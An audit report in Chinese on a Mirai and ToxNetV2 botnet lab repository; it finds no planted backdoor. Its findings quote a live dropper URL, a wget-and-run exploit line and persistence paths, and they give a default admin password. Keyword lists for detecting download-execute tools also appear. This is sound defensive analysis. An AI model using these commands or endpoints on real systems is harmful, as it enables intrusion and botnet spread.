# Atomic-Lab 基础设施与脚本后门审计报告

- 审计对象：`Y:\源码\源码\atomic-lab-main`（以下简称“仓库”）
- 审计日期：2026-12-31（Asia/Shanghai）
- 审计方式：只读静态审计 + 与上游基线的 SHA-256 哈希比对；**未执行**仓库内任何脚本、构建、下载或提交的二进制
- 审计范围：`scripts/**`、`configs/**`、根 `.gitignore`/`README*`/`CHANGELOG.md`、`integrations/toxnetv2/**`、`mirai/**`（不含构建输出）、`third_party/**` 的元数据/构建脚本/non-vendor 追加、`botnet-sources/_tools/**` 与 `botnet-sources` 顶层文档及 manifest
- 明确排除：`internal/botnet/**`、`internal/propagation/exploit/**`、`mirai/build/**`、`bin/**`、`third_party` 内 toxcore/libsodium 的逐文件 C 代码通读、`botnet-sources` 下 120 个已下载的第三方恶意仓库本体
- 结论：**在本次审计范围内，未发现由本仓库作者植入的、未声明的后门或供应链植入物。** 发现的若干高风险项均属于“文档化/有意的实验室或参考代码功能”，其中 `third_party/toxnetv2/**` 本身是公开的 P2P 僵尸网络框架源码（参考保留，未接入根构建），必须与“隐藏植入”区别对待。

---

## 1. 方法论与审查范围

### 1.1 静态检查

1. 枚举范围内全部文件，检查隐藏文件/目录、重解析点（符号链接、junction）、NTFS 备用数据流（ADS）、压缩包、双扩展名文件、`.git/hooks`。
   - 仓库快照中**不存在 `.git` 目录**，因此不存在 git hooks、git config 或本地 hooks 路径注入。
   - 范围文件未发现符号链接/重解析点；对 165 个文件检查 `Get-Item -Stream *`，`extra_streams=0`（无 NTFS ADS）。
   - 范围内没有自解压/嵌套压缩包；`.gitignore` 正确忽略了 `/bin/`、`/data/`、`/certs/`、`/secrets/`、`/artifacts/`、`/logs/`、`/botnet-sources/` 和 Mirai 构建输出。
2. 对 142 个文本/脚本文件做高信号关键词扫描（不区分大小写），覆盖：
   `Invoke-Expression`、`IEX`、`DownloadString`、`DownloadFile`、`Invoke-WebRequest`、`FromBase64String`、`certutil`、`bitsadmin`、`mshta`、`schtasks`、`reg add`、`Start-BitsTransfer`、`Add-Type`、`Assembly.Load`、`rundll32`、`wscript`、`Start-Process`、`New-Service`、`sc.exe`、`wmic`、`vssadmin`、`bcdedit`、`Set-MpPreference`、`chmod +x`、`LD_PRELOAD`、`/etc/passwd`、`/etc/shadow`、`authorized_keys`、`crontab`、`systemd`、`.ssh/`、`AWS_`、`GITHUB_TOKEN`、`cookie`、`base64 -d`、`eval(`、`child_process`、`telegram`、`discord`、`webhook`、`t.me/`、`ngrok`、`pastebin` 等。
   - 命中项均落在：项目/混淆说明文档、上游恶意代码的攻击字符串、或 `third_party/toxnetv2` 参考代码；**构建脚本、PowerShell 脚本、JS 工具中没有 `Invoke-Expression`、`DownloadString`、`-enc`、`certutil`、`bitsadmin`、`mshta`、`schtasks`、`reg add`、`base64 -d`、`eval(`、`child_process`（除下载工具调用 `tar` 外）等**。
   - 对 117 个脚本/配置/JSON/YAML/TOML 文件扫描长度 ≥80 的 base64 形态块，命中 0。
3. 检查环境变量/凭据读取：PowerShell 脚本只读取 `GOROOT/GOPATH/GOMODCACHE/GOCACHE/GOPROXY/GOSUMDB/GOFLAGS/GOOS/GOARCH/CGO_ENABLED/GOARM/GOMIPS/ZIG/GO/ZIG_*`；Mirai CNC 只读取 `MIRAI_*`（README 已文档化）；C 侧只读取 `MIRAI_SCAN_CIDRS` 与 `MIRAI_LOADER_BINS_DIR`。未发现读取 AWS/云凭据、浏览器数据、shell 历史、SSH 私钥或通用环境变量的代码。
4. 检查 `go:generate`、`go:linkname`、`go:embed`、`go.mod replace`、`go.work`：范围内生产 Go 文件无 `go:generate`/`go:linkname`；根模块和子模块 `go.mod` 均无 `replace`。依赖均为知名模块并带 `go.sum` 版本+哈希固定。
5. 检查脚本调用的外部程序：`go`、`gofmt`、`zig`、`capa`、`yara`、`tar`、`c2-tool.exe`、`packer.exe`、交叉编译器、`apt-get`/`dpkg`/`iptables`/`tor`。均为构建/测试/文档化功能所需，未见随机路径下的未知二进制。
6. 解码 Mirai 端点/字符串表：对 `table.c` 中 46 条静态 `add_entry(...)` 按 `table_key=0xdeadbeef` 的 XOR 字节 `0x22` 解码，得到 Mirai 标准命令、UA、`/proc`、`/etc/resolv.conf` 等字符串以及一条原版的 `https://youtu.be/dQw4w9WgXcQ`（Mirai 原作者的彩蛋，用作 killer 的“安全进程”字符串）；**未发现隐藏 C2 或外联地址**。CNC/扫描回调地址由编译期宏 `MIRAI_CNC_HOST/PORT`、`MIRAI_SCAN_CALLBACK_HOST/PORT` 写入 XOR 表，默认均为 `127.0.0.1`。

### 1.2 上游基线比对（哈希级）

| 对象 | 基线 | 结果 |
|---|---|---|
| `third_party/toxnetv2/**`（排除 `toxcore-0.2.22`、`toxcore_build_mips`、`libsodium-stable`、`cross_libs`） | 仓库自带的 `botnet-sources/c2-frameworks/Sewer2K__ToxNetV2`（另与 `testitok__ToxNetV2`、`Meresye__ToxNetV2` 交叉核对） | **39/39 文件 SHA-256 完全一致**；与 `asarlashmit__ToxNetV2` 的差异仅在 `net/config.go`：本仓库保留了占位符管理员/空 SSHKey，而该 fork 写入了真实管理员 Tox ID 和 SSH 公钥 → 本仓库**没有**继承那组外部密钥 |
| `third_party/_mirai-2016/**` | `botnet-sources/iot-botnets/jgamblin__Mirai-Source-Code` | **79/79 文件 SHA-256 完全一致**，原始快照未被改动 |
| `mirai/**`（排除 build 输出） | `third_party/_mirai-2016/**` | 29 个文件相同、50 个文件按 `CHANGELOG`/`mirai/README.md` 所述做了实验室化修改、18 个文件为新增（测试、CNC 配置/DB 代码、`scan_allowlist.h`、构建脚本等）；修改方向与文档一致（回环默认、输入校验、限制、SQL 参数化），未发现与文档不符的额外网络/执行逻辑 |
| `mirai/dlr/release/*`、`mirai/loader/bins/*`（17 个预编译二进制） | `third_party/_mirai-2016/**` 同路径 | **17/17 SHA-256 完全一致**；ASCII 字符串中未抽取到 HTTP(S)/IP/域名 |
| `third_party/c-toxcore-0.2.25/` | `botnet-sources/ecosystem-extras/TokTok__c-toxcore` | 基线为较新的 main 快照（文件集合不同，无法做版本级全量一致性结论）；核对了 `autogen.sh` 等构建脚本与 `other/bootstrap_daemon/websocket/*` 等新增脚本，内容为上游 Docker/CI/构建逻辑，无异常下载/执行 |
| `third_party/toxcore-0.2.25-windows-x86_64/bin/*` | 无本地同版本二进制基线 | 对全部 PE/DLL 做字符串扫描：仅 `save-generator.exe` 出现一个 IP `185.14.30.213`，上下文为 `Connected to the tox network` 与一个 Tox 公钥，属于上游工具内置的 DHT bootstrap 节点；`libtoxcore.dll` 未出现外部 URL；未发现 telegram/discord/webhook/wget/curl 等字符串 |

> 说明：`mirai` 对基线是“有意修改”而非“被篡改”，其安全声明见 `mirai/README.md` 的 “Lab safety controls” 与 `CHANGELOG.md`。本报告只对修改后的实际代码做复核，不将差异本身视为后门。

### 1.3 覆盖文件清单

- `scripts/`：8 个 `.ps1` 全量阅读（`build-all`、`build-mirai`、`build-bootstrapped-agent`、`build-pwnkit-assets`、`check-all`、`detect-bench`、`goenv`、`smoke-cli`）。
- `configs/`：`c2.example.toml` 全量阅读（监听均为回环，`autopilot`/`toxnet` 默认关闭）。
- 根文档：`.gitignore`、`README.md`、`README.zh-CN.md`、`README-SOURCE.md`、`CHANGELOG.md`、`PACKAGE-INFO.txt`、`FORUM-POST.md`。
- `integrations/toxnetv2/`：`README.md`、`go.mod`、`go.sum`、`cmd/tox-transport/main.go`、`cmd/tox-transport/engine.go`、`internal/bootstrap/bootstrap.go`、`internal/protocol/protocol.go` 及 2 个测试文件。
- `mirai/`（97 个文件，排除 `build/`）：全部 shell 构建/检查脚本；`mirai/mirai/cnc/*.go`（生产代码与测试）；`mirai/mirai/bot/` 修改文件与新增 `config.h`/`scan_allowlist.h`/测试；`loader/`、`dlr/`、`tools/` 的修改与脚本；文档与 ForumPost；17 个预编译 DLR 哈希比对。
- `third_party/`：`README.md`；`toxnetv2/` 非 vendor 文件全量（脚本、`main.go`、`net/`、`payloads/`）；`c-toxcore-0.2.25/` 的顶层构建/CI 脚本与 `websocket`/`proxy` 等新增脚本；Windows 发行包二进制字符串扫描；`_mirai-2016/` 哈希比对。
- `botnet-sources/_tools/`：`download-repo.mjs`、`make-catalog.mjs` 全量阅读；顶层 `README.md`、`CATALOG.md`、`go.mod`、`_manifests/catalog.csv`（122 行）及 6 个分类的 `manifest.jsonl` 状态/字段抽查与全文关键词扫描。

---

## 2. 发现表

严重度说明：**高**=可直接导致未授权代码执行/凭据接管；**中**=需要特定条件、破坏性操作或供应链信任问题；**低**=有限影响或需人工误操作；**信息**=已核实的既定行为/文档项。判定分“有风险的非后门”“上游参考恶意代码（有意保留）”“有意功能”等，**不是**对实验室/恶意软件用途的合规评价。

| 编号 | 严重度 | 文件:行 | 证据（原文/事实） | 判定 | 处置建议 |
|---|---|---|---|---|---|
| F-01 | 中 | `botnet-sources/_tools/download-repo.mjs:174-198` | `const tar = spawnSync('tar', ['-xf', zipPath, '-C', tmpDir, '--strip-components', '1'], ...)`；`extractRc` 只记录不参与成功判定，随后只检查 `tmpDir` 是否非空就 `renameSync(tmpDir, destDir)`；归档来自任意 GitHub 仓库，`archive_sha256` 仅记录不校验；未拒绝归档内的绝对路径、`..`、符号链接/硬链接 | **有风险的非后门**（下载器设计使然；取决于系统 `tar` 的默认防护，未证实可逃逸） | 检查 `tar.status===0` 才算成功；解压前/后用逐条目校验拒绝绝对路径、`..`、symlink/hardlink/device；在无网络、只写临时目录的沙箱内解压；校验上游归档哈希（在 manifest 中与可信摘要比对）；不要把解压结果自动移入源码树 |
| F-02 | 中 | `third_party/toxnetv2/xcompile_libs.sh:7,22-25,37-42` | `BASE_MIRROR="https://reflection.grit.ucsb.edu/debian/debian/pool/main"`；对 9 个架构执行 `wget ... .deb` → `dpkg -x`，无校验和/签名固定；`third_party/toxnetv2/build.sh:25` 随后用 `cross_libs` 中的 `-ltoxcore -lsodium` 链接生成 payload | **上游参考代码自带的高风险供应链步骤**，非本仓库植入 | 不要在构建/开发主机上运行；如需使用，改为 Debian 官方/内部可信镜像 + 明确的 sha256 校验；最好直接删除该 legacy 辅助脚本，或仅在隔离容器中执行 |
| F-03 | 低 | `third_party/toxnetv2/nig.sh:11-24` | `wget -q "https://github.com" -O toxcore_v0.2.18.tar.gz` 后 `file` 检查并 `tar -xf`；该 URL 只是占位符，当前必然下载失败；无校验 | **上游遗留的坏脚本**，不构成后门 | 直接忽略/删除；不要把它“修好”为未固定版本的任意下载地址 |
| F-04 | 中 | `third_party/toxnetv2/tor.sh:29,58-112,139-185` | root 运行；`apt-get install -y tor`；覆盖 `/etc/tor/torrc`；`iptables -t nat -F` 与 `iptables -F` 清空全部规则；`pkill tor`、`pkill -f toxnet-c2`；`trap cleanup EXIT` 恢复 | **文档化的 Tor 匿名化脚本，破坏性/影响面大**；不是后门 | 仅在一次性 VM/网络命名空间/容器中运行；不要清空全局 iptables，改为独立链；增加 dry-run 与失败时不破坏原规则的恢复流程；无需时保留但禁止在共享主机执行 |
| F-05 | 中 | `third_party/toxnetv2/payloads/selfrep.go:28`；`payloads/linux.go:612,622,636-652` | `static const char *dropper_url = "http://178.62.253.101/bins/kaf.sh";`；多个 IoT 漏洞利用字符串在受害设备上 `wget %s -O /tmp/kaf.sh; sh /tmp/kaf.sh`；`linux.go` 写入 crontab、`/etc/rc.local`、`/etc/systemd/system/toxnet.service` 并启用 | **上游 ToxNetV2 恶意代码（参考保留）**；与上游基线 39/39 文件哈希一致，不是本地植入 | 该目录按 `third_party/README.md` 仅作参考，绝不运行；若发行物不允许携带恶意源码，应移出发行包/隔离到明显标注的 quarantine；在 CI 增加阻止其被编译进主模块的检查；不要把它当作本项目的后门清理目标而误删依赖它的研究文档 |
| F-06 | 信息/中 | `third_party/toxnetv2/net/config.go:4,16-19` | 本仓库副本：`var Admins = []string{"YOUR QTOX ID HERE"}`、`SSHKey: ""`；但 `Persistence.Enabled: true`、`Method: "all"`、`HideProcess: true`。与 `Sewer2K/testitok/Meresye` 基线逐字节一致 | **未发现硬编码的外部管理员/作者后门**；持久化默认开启是框架自身能力 | 保持参考状态；如任何环境曾运行该 C2，检查其 `./c2.data`、shell rc、cron、systemd、`authorized_keys` 并清理 |
| F-07 | 低 | `integrations/toxnetv2/cmd/tox-transport/main.go:39,64-73`；`internal/bootstrap/bootstrap.go:19,41-74` | `-remote-bootstrap` 默认 `true`，启动时 GET `https://nodes.tox.chat/json`（2 秒超时、1 MiB 上限）；静态节点为 5 个公开 Tox bootstrap 节点（`144.217.167.73`、`tox1.mf-net.eu`、`172.105.109.31`、`tox.initramfs.io`、`188.245.84.166`，端口 33445） | **有意的自举网络请求，README 已说明**（第 94/166 行），非隐蔽外联 | 离线实验室可显式传 `-remote-bootstrap=false`；如组织有 egress 白名单，登记这些节点或固定只使用内部自建节点 |
| F-08 | 低 | `integrations/toxnetv2/cmd/tox-transport/main.go:37`；`cmd/tox-transport/engine.go:129-166`；根 `.gitignore:1-24` | savedata 默认 `./tox-transport.data`，内容是 Tox 身份私钥；虽然写入时 `MkdirAll(0700)`、`tmp.Chmod(0600)` 且原子 rename，但 `.gitignore` 中没有 `tox-transport.data`/`*.data` 条目 | **有风险的默认密钥落盘位置**（可能被误提交），非后门 | 在 `.gitignore` 增加 `tox-transport.data`、`c2.data`、`*.data`（或至少 `*.tox.data`）；把默认路径改到 `/secrets/`（已在 `.gitignore`）或要求显式传 `-savedata`；检查历史提交中是否已出现该文件并轮换密钥 |
| F-09 | 低 | `scripts/build-bootstrapped-agent.ps1:3-9,37`；`scripts/build-all.ps1:106-109` | 参数 `-EnrollToken`/`-Pin`/`-PackKey` 通过命令行传入，`-ldflags "-s -w -X main.defaultC2=$C2 -X main.defaultEnrollID=$EnrollID -X main.defaultEnrollToken=$EnrollToken -X main.defaultPin=$Pin"`；`PackKey` 作为 `packer.exe` 命令行参数 | **有意的实验室构建功能**，但秘密会出现在 shell 历史/进程列表并被编入二进制 | 改用环境变量/受限权限文件/stdin 传秘密；避免在 CI 日志打印命令行；为 lab token 设置短有效期并只在一次性 VM 使用；构建产物按敏感文件管理 |
| F-10 | 中 | `mirai/mirai/cnc/schema.sql:33-37,79-82` | 仅在不存在 `admin` 用户时插入 `username='admin'`、`password='sha256:add3bb471cf2f7102fdfe8f3b9b155f3f09fdfbfccdd66294c5d781b1baf12f6'`；实测该哈希等于 `sha256("MiraiLab-ChangeMe!")` | **文档化的实验室默认管理员**（README 第 110-114 行明确要求轮换）；非隐藏后门，但暴露即高危 | 生产/联网环境禁止使用该默认账户；初始化时要求显式 `-bootstrap-admin-password` 或生成随机口令并只打印一次；在首次登录强制改密；保持 admin/API 监听回环默认并在边界加访问控制 |
| F-11 | 低 | `mirai/scripts/cross-compile.sh:55-88` | `tar -xjf "$archive" -C "$tmp_dir"` 解压本地传入的 legacy 工具链，之后只检查 `cross-compiler-$target` 或 `$target` 子目录存在，无归档哈希与条目校验 | **legacy 工具脚本的提取风险**，非后门；归档不由脚本下载 | 只使用可信来源的工具链包并校验 sha256；在隔离目录/容器中解压；校验归档成员路径，拒绝 symlink/`..` |
| F-12 | 信息 | `mirai/mirai/cnc/admin.go:100-111` | 登录后打印 `"Masking connection from utmp+wtmp..."`、`"Hiding from netstat..."`、`"Removing all traces of LD_PRELOAD..."` 等文案，但代码中无对应 utmp/wtmp/netstat/LD_PRELOAD 操作 | **原版 Mirai 的装饰性文案**，不是隐藏反取证实现 | 保留不影响功能；可删除以免误导审计/运营人员 |
| F-13 | 信息 | `mirai/mirai/bot/table.c:111-117`；`config.h:22-39`；`scan_allowlist.h:158-232` | 端点由 `add_host_entry/add_port_entry` 从编译期宏生成，默认 `MIRAI_CNC_HOST="127.0.0.1"`/`23`、`MIRAI_SCAN_CALLBACK_HOST="127.0.0.1"`/`48101`；XOR 0x22 解码 46 条字符串无隐藏外联（`https://youtu.be/dQw4w9WgXcQ` 为原版彩蛋）；扫描器 `MIRAI_SCAN_CIDRS` 未设置时只允许 `127.0.0.0/8`，失败关闭 | **有意的 Mirai 混淆与实验室安全控制**，已核实默认端点/允许列表 | 保持；不要把 XOR 混淆本身当作后门；部署时如覆盖宏，确保只在隔离网段并记录构建参数 |
| F-14 | 信息 | `mirai/dlr/release/*`、`mirai/loader/bins/*` | 17 个预编译 DLR 与 `third_party/_mirai-2016` 同路径文件 SHA-256 全部一致；字符串中无 URL/IP/域名 | **上游快照二进制，未被替换** | 可继续作为构建参考；更稳妥的是在发布流程中重建并比对哈希 |
| F-15 | 信息 | `third_party/toxcore-0.2.25-windows-x86_64/bin/save-generator.exe` | 字符串出现 `185.14.30.213` 与公钥 `2555763C...`，上下文为 `Connected to the tox network`、`Failed to bootstrap`；其余 PE/DLL 未出现异常 URL/token | **上游 toxcore 发行工具内置的 DHT bootstrap 节点**（`save-generator` 工具本身），非本仓库植入 | 接受发行包校验和 `third_party/README.md` 的记录；如组织禁止外部 DHT，仅使用自建节点/不运行该工具 |
| F-16 | 信息 | `mirai/ForumPost.md`、`mirai/ForumPost.txt`、`third_party/toxnetv2/README.md` | 文档中含历史下载地址（`pastebin.com`、`santasbigcandycane.cx`、`hackforums.net`、`65.222.202.53`）与攻击命令示例；`ForumPost.txt` 含一个零宽字符（原版论坛帖复制痕迹） | **历史资料/上游文档**，不被构建或运行引用 | 作为文档保留即可；如发行物做“无外链/无恶意 URL”扫描，应将其列入文档豁免或移出生产分发；绝不要把文档命令当操作步骤执行 |
| F-17 | 信息 | `botnet-sources/_tools/make-catalog.mjs:72`；`botnet-sources/CATALOG.md`、`README.md`、`_manifests/catalog.csv` | 生成器把本地绝对路径 `Y:\源码\源码\atomic-lab-main\botnet-sources` 写入 `CATALOG.md`；122 行 CSV 全部符合 `owner/repo` 形态；目录中只出现 `github.com` 来源，未见 telegram/discord/webhook/magnet 等；6 个 `manifest.jsonl` 状态为 120 `downloaded`、3 `not_found_or_no_default_branch`、4 `too_large`、1 `already_exists`、1 `network_error` | **文档/目录生成器的信息暴露**，非后门 | 生成器改为写入相对路径或从参数读取根路径，避免泄露构建机目录结构；目录本身作为未受信任样本集合隔离保存 |

---

## 3. 已确认的后门/植入物

**无。** 在本次范围内未发现需要按“后门/供应链植入物”删除的对象。具体已核实：

- **无隐藏的下载-执行链**：`scripts/**`、`integrations/toxnetv2/**`、`mirai` 的 shell/Go 构建脚本、`botnet-sources/_tools/*.mjs` 中不存在 `curl|sh`、`wget|sh`、`DownloadString`、`Invoke-Expression`、`-enc`、`certutil`、`bitsadmin`、`mshta`、`base64 -d | sh` 等模式。仅有的网络调用为：`download-repo.mjs` 的 GitHub codeload/API、`xcompile_libs.sh` 的 Debian 镜像、`tor.sh` 的 `apt-get`/Tor 检查 URL、`integrations/toxnetv2` 的 `nodes.tox.chat`。
- **无隐藏的持久化/计划任务安装**：仓库自身的构建/配置脚本不写 cron、systemd、rc.local、Run 注册表、Startup 目录、`authorized_keys`。此类字符串仅出现在：`third_party/toxnetv2/payloads/linux.go`（上游参考恶意代码）、`mirai` 的原版 Mirai 行为说明、以及根文档对 `internal/persist`/`internal/stealer` 的功能描述（不在本审计范围的核心代码内）。
- **无隐藏的凭据/浏览数据读取**：脚本只读取 Go/Zig/Mirai 相关环境变量；没有 AWS/云、浏览器 cookie、SSH 私钥、shell 历史、`.env` 的读取或外传。Mirai 的 `scanListen` 会输出 telnet 凭据到 stdout，以及 `loader` 接受 stdin 凭据，都是 Mirai 实验室功能的公开行为，不是隐藏外传。
- **无隐藏外联端点**：所有 IP/域名均已在附录 B 归类；未发现 Telegram、Discord、webhook、ngrok、Pastebin、短链等隐蔽通道。`third_party/toxnetv2` 中的 `178.62.253.101` 是上游恶意代码自身的 dropper 地址，与本仓库构建/安装链无调用关系。
- **无恶意 git hooks / 符号链接 / ADS / 隐藏文件**：仓库无 `.git`；无 reparse point；无 NTFS 备用流；隐藏文件仅为上游 `.github`/`.circleci` 等 CI 配置（在 `third_party` vendor 快照内）。
- **无恶意 `go:generate` / 依赖替换**：未发现 `go:generate`、`go:linkname`，所有 `go.mod` 无 `replace`，无 `go.work` 影响根/子模块。
- **无测试专用后门**：Mirai CNC 测试（50 个顶层测试）只用 `sqlmock`、`net.Pipe`、临时文件/内存；toxnetv2 测试只用 `httptest` 回环 server；测试不访问外网、不执行外部命令、不读取真实凭据。

---

## 4. 意图明确但高风险的项目（不要盲目删除）

1. **`mirai/**`（实验室版 Mirai 栈）**：README 明确其为 opt-in、未接入根构建；回环默认、扫描 fail-closed 允许列表、CNC 数据库凭据必填等均属于安全化改造。删除会破坏 Mirai 实验室与相关文档/测试；如不需要此栈，应整体移出并连同 `mirai/README.md` 一起处理，而不是删单个文件。
2. **`third_party/toxnetv2/**`、`third_party/_mirai-2016/**`**：前者是上游 P2P 僵尸网络框架的完整源码（含自复制/持久化/攻击模块），后者是 2016 Mirai 原始快照；两者均按 `third_party/README.md` 定位为“参考/比对，不作为构建依赖”。它们本身即恶意软件参考，**不是**本仓库隐藏植入；若发行政策不允许携带，应整体 quarantine/移出，而不是当作“可清理的依赖”删除。
3. **`third_party/c-toxcore-0.2.25/**` 与 Windows 发行包**：`integrations/toxnetv2` 的 cgo 传输依赖这个补丁版本；`third_party/README.md` 记录了归档 SHA-256，且明确不使用 ToxNetV2 自带的有漏洞 `toxcore-0.2.22`。不要因“第三方二进制”而直接删除，否则会破坏可选 Tox 传输。
4. **`integrations/toxnetv2` 的远程 bootstrap**：默认访问 `nodes.tox.chat` 是文档化设计；可用 `-remote-bootstrap=false` 关闭，或只保留静态/内部节点。不要把它误判为后门外联。
5. **`scripts/build-bootstrapped-agent.ps1`、`scripts/build-all.ps1 -PackKey`**：把 C2 地址、enrollment 令牌、SPKI pin、打包密钥编译进 agent 是实验室 provisioning 设计，不是隐藏后门；风险在于秘密通过命令行/二进制保存。应按 F-09 加固而不是删除构建能力。
6. **Mirai bootstrap admin 与 `schema.sql`**：默认 `admin/MiraiLab-ChangeMe!` 是明确写入 README 的实验室初始化方式；应改为安全初始化，而不是删除 schema 导致 CNC 无法创建表。
7. **`third_party/toxnetv2/tor.sh`、`xcompile_libs.sh`**：上游参考代码的构建/匿名化辅助；不要直接执行，但删除前需确认没有研究复现流程引用它们。建议保留但加“禁止在生产主机运行”的说明或移到隔离目录/容器镜像中。
8. **`botnet-sources/**`**：这是明确记录为未受信任恶意样本的研究目录（`.gitignore` 已排除），不是产品依赖；不要把它当作仓库后门清理，也不要在宿主机上构建/运行其中内容。
9. **Mirai 的 XOR 字符串表与 `TABLE_KILLER_SAFE = https://youtu.be/...`**：原版 Mirai 设计/彩蛋，解码后无外联逻辑；删除会破坏 bot 表初始化。

---

## 5. 加固建议

1. **归档解压安全（优先）**
   - 修改 `download-repo.mjs`：仅当 `tar.status === 0` 才认为解压成功；在解压前用允许列表校验条目（拒绝绝对路径、`..`、symlink、hardlink、设备文件），或改用带安全路径校验的 zip 库；在无网络、仅写 scratch 目录的沙箱/容器内解压；将下载的归档 SHA-256 与可信目录/固定记录比对后再使用。
   - `mirai/scripts/cross-compile.sh` 同理：校验本地归档 sha256，解压前检查成员路径，拒绝链接文件；使用无网络隔离环境。
2. **移除/替换不受控的依赖下载源**
   - 不运行 `third_party/toxnetv2/xcompile_libs.sh` 于开发/构建机；若必须用，改为官方 Debian snapshot 镜像 + 明确 sha256/签名。`nig.sh` 的失效占位 URL 建议删除。
   - 供应链上继续依赖官方 `go.sum` 校验；评估 `GOPROXY=https://goproxy.cn,direct`、`GOSUMDB=sum.golang.google.cn` 是否为组织允许的代理；更严格场景固定内部 proxy 并记录 Go toolchain 哈希。
3. **密钥与秘密处理**
   - 在 `.gitignore` 增加 `*.data`（至少 `tox-transport.data`、`c2.data`、`temp_linux_stub.c`、`toxnet-c2`、`bots/*`）；默认 savedata 改到 `/secrets/`（已忽略）或强制显式 `-savedata`。
   - `build-bootstrapped-agent.ps1` / `build-all.ps1` 的 `-EnrollToken`、`-Pin`、`-PackKey` 改为从环境变量/权限 0600 的文件/stdin 读取；CI 中不留命令行；构建产物按秘密等级管理；实验室 enrollment token 使用短 TTL。
   - 轮换任何曾出现在提交历史/构建日志中的 `enroll` 令牌、Tox savedata、打包密钥；审计 `git log` 中是否出现过 `tox-transport.data`、`c2.data`。
4. **Mirai 默认管理员**
   - 取消 schema 中的固定管理员插入，改为 `-init-admin` 显式一次性口令输入；首次登录强制改密；校验数据库 `users` 中不存在默认哈希。确保 admin/API 监听回环、MySQL 不暴露到不可信网络。
5. **ToxNet 传输**
   - 默认 `-remote-bootstrap=false`（或在离线实验室直接关闭）；对 `nodes.tox.chat` 返回值保持现有 2s/1MiB 上限与字段校验；将 `-allow-pubkeys` 作为强制配置项（当前默认空列表会拒绝所有 peer，安全但容易误用为“全部拒绝”）。
   - 为 `tox-transport` 增加显式“是否写入 savedata”的策略与文件权限检查；避免在仓库根目录运行。
6. **Tor 脚本**
   - 仅限一次性 VM/网络命名空间；用独立 iptables 链代替 `-F` 全表清空；为 `pkill` 限定 PID/进程名；增加 `--dry-run` 与失败回滚；不在无提示情况下 `apt-get`。
7. **参考恶意代码隔离**
   - 将 `third_party/toxnetv2/**`、`third_party/_mirai-2016/**` 在发行包中排除（或放到独立 `quarantine/` 并加明确标记）；在 CI 增加检查：主模块编译不得引用 `third_party/toxnetv2/payloads`/`net`；同时保留研究所需的哈希与来源记录，避免“为了清洁”破坏可复现性。
   - 如果组织政策要求，可在 `third_party/toxnetv2/payloads/selfrep.go` 等位置用文档化补丁将 `178.62.253.101` 替换为 `203.0.113.10`/`example.invalid` 等不可路由占位（仅对参考副本；不要误接入真实恶意地址）。
8. **检测/回归**
   - 增加 pre-commit/CI 扫描：`Invoke-Expression`、`DownloadString`、`-enc`、`base64 -d`、`curl|sh`、`wget|sh`、`certutil`、`bitsadmin`、`mshta`、`schtasks`、`reg add`、`authorized_keys`、`crontab` 写入、`go:generate`、`replace` 等；对 `scripts/`、`mirai` 构建脚本、`integrations/` 的告警视为阻断。
   - 对 `botnet-sources` 的下载记录保留 manifest 的 `archive_sha256` 并在第二次使用时校验；记录 `tar` 退出码。
9. **文档卫生**
   - `make-catalog.mjs` 不要把本机绝对路径写入 `CATALOG.md`（泄露构建机目录结构）；`ForumPost.*` 等历史文档中的外链在发行物安全检查中单独归类，不要与可执行代码混扫。
   - 删除/弱化 `admin.go` 的虚假“隐藏 netstat/utmp”文案（可选，避免误导运营判断）。
10. **持续审计**
    - 对 `mirai` 后续改动继续以 `third_party/_mirai-2016` 为基线做 diff 审核；每次升级上游时重新比对 `third_party/toxnetv2` 与公开仓库哈希，并确认 `net/config.go` 不含真实管理员/SSH key。

---

## 附录 A：关键词扫描结果摘要（可复现）

- 扫描文件数：142（范围内文本/脚本/源码；排除 `botnet-sources` 的 120 个第三方仓库本体、`third_party` 的 toxcore/libsodium 逐文件 C、build 输出、`bin/`）。
- 长 base64 形态块（≥80 字符）扫描：117 个脚本/配置/JSON/YAML/TOML 文件，命中 0。
- 高信号命令词命中：
  - `curl`/`wget`：仅 `tor.sh:121`（`curl ... https://check.torproject.org/api/ip`，文档化 Tor 检查）、`xcompile_libs.sh:22`（下载 `.deb`）、`nig.sh:14`（失效占位）、`third_party/toxnetv2` payload/文档中的攻击字符串、`README`/`ForumPost` 文档。
  - `nohup`/`LD_PRELOAD`：仅文档（`README-SOURCE.md`/`FORUM-POST.md`/`CHANGELOG.md` 对 agent 功能说明）与 `admin.go` 装饰文案；脚本中无执行。
  - `crontab`/`systemd`/`authorized_keys`：仅 `third_party/toxnetv2/payloads/linux.go`（上游参考）、`configs/c2.example.toml` 的 `authorized_keys_file` 配置、`CHANGELOG.md`/`README-SOURCE.md` 的功能描述。
  - `base64`/`FromBase64String`/`-enc`/`Invoke-Expression`/`DownloadString`/`certutil`/`bitsadmin`/`mshta`/`schtasks`/`reg add`：脚本与 JS 工具中 **0 命中**（仅在文档或 Go/C 代码的普通字段名中出现，如 `encoding/hex`、`sha256:`）。
- 环境变量读取：仅 Go/Zig/Mirai 相关（见 1.1 第 3 条）。
- `go:generate`/`go:linkname`/`go:embed`：生产 Go 代码 0 命中；`go.mod` 无 `replace`。

## 附录 B：范围内端点/URL/IP 归类

| 端点/字符串 | 位置 | 归类 |
|---|---|---|
| `https://goproxy.cn,direct`、`sum.golang.google.cn` | `scripts/*.ps1`、`goenv.ps1` | 文档化的 Go 模块代理/校验和数据库配置 |
| `https://ziglang.org/download/` | `scripts/build-pwnkit-assets.ps1:7`（注释） | 工具链下载说明，无自动下载代码 |
| `https://nodes.tox.chat/json` | `integrations/toxnetv2/.../bootstrap.go:19`；`third_party/toxnetv2/net/init.go:62` | 公开 Tox DHT 节点列表（前者文档化，可关） |
| `144.217.167.73`、`tox1.mf-net.eu`、`172.105.109.31`、`tox.initramfs.io`、`188.245.84.166` | `integrations/toxnetv2/internal/bootstrap/bootstrap.go:41-73` | 公开 Tox bootstrap 节点（端口 33445） |
| `https://check.torproject.org/api/ip` | `third_party/toxnetv2/tor.sh:121` | Tor 出口 IP 检查（文档化匿名化脚本） |
| `https://github.com`（owner/repo）、`https://codeload.github.com/...`、`https://api.github.com/repos/...` | `botnet-sources/_tools/download-repo.mjs:42,66,79` | GitHub 归档下载（本项目的 samples 采集工具） |
| `https://reflection.grit.ucsb.edu/debian/debian/pool/main` | `third_party/toxnetv2/xcompile_libs.sh:7` | 第三方 Debian 镜像（见 F-02，建议替换） |
| `http://178.62.253.101/bins/kaf.sh` | `third_party/toxnetv2/payloads/selfrep.go:28` | 上游恶意代码的 dropper URL（参考，未接入构建） |
| `http://purenetworks.com/HNAP1/...` | `third_party/toxnetv2/payloads/selfrep.go:191` 等 | 上游 exploit 请求字符串（参考） |
